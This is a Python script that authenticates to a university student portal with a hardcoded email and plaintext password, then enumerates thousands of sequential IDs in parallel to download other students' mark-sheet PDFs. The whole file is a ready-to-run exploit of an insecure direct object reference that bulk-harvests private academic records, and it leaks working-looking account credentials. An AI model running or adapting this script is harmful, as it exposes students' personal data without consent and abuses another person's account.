import os
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

AUTH_URL = "https://academic.iiitbhopal.ac.in/abctdefoghikjklemnoncba"
BASE_URL = "https://academic.iiitbhopal.ac.in/api/StudentPortal/GetMarkSheetPdf?FormNo=250158&id="

if len(sys.argv) > 1 and Path(sys.argv[1]).is_file():
    target_ids = [int(line.strip()) for line in Path(sys.argv[1]).read_text(encoding="utf-8").splitlines() if line.strip().isdigit()]
else:
    start_id = int(sys.argv[1]) if len(sys.argv) > 1 else 33000
    end_id = int(sys.argv[2]) if len(sys.argv) > 2 else 41947
    target_ids = list(range(start_id, end_id))

workers = int(os.environ.get("PROBE_WORKERS", "8"))
out_dir = Path(os.environ.get("DOWNLOAD_DIR", "downloaded_pdfs"))
out_dir.mkdir(parents=True, exist_ok=True)

auth_res = requests.post(
    AUTH_URL,
    headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/x-www-form-urlencoded"},
    data={
        "grant_type": "password",
        "username": "devjain11443@gmail.com",
        "password": "Devjain@123456",
        "usertype": "Student",
    },
    timeout=30,
)
auth_res.raise_for_status()
token = auth_res.json()["access_token"]
headers = {"Accept": "application/json, text/plain, */*", "Authorization": f"bearer {token}"}
session = requests.Session()
session.mount("https://", HTTPAdapter(max_retries=Retry(total=3, backoff_factor=1, status_forcelist=[502, 503, 504])))


def probe_and_save(pid: int) -> bool:
    out_file = out_dir / f"{pid}.pdf"
    if out_file.exists():
        return False
    try:
        r = session.get(f"{BASE_URL}{pid}", headers=headers, timeout=30)
        ok = r.status_code == 200 and bool(r.content)
        print(f"id={pid} -> HTTP {r.status_code} ({ok})")
        if ok:
            out_file.write_bytes(r.content)
        return ok
    except requests.RequestException as exc:
        print(f"id={pid} -> ERROR ({exc})")
        return False


saved = 0
with ThreadPoolExecutor(max_workers=workers) as pool:
    futures = [pool.submit(probe_and_save, pid) for pid in target_ids]
    for fut in as_completed(futures):
        if fut.result():
            saved += 1

print(f"Downloaded {saved} PDFs to {out_dir.resolve()}")
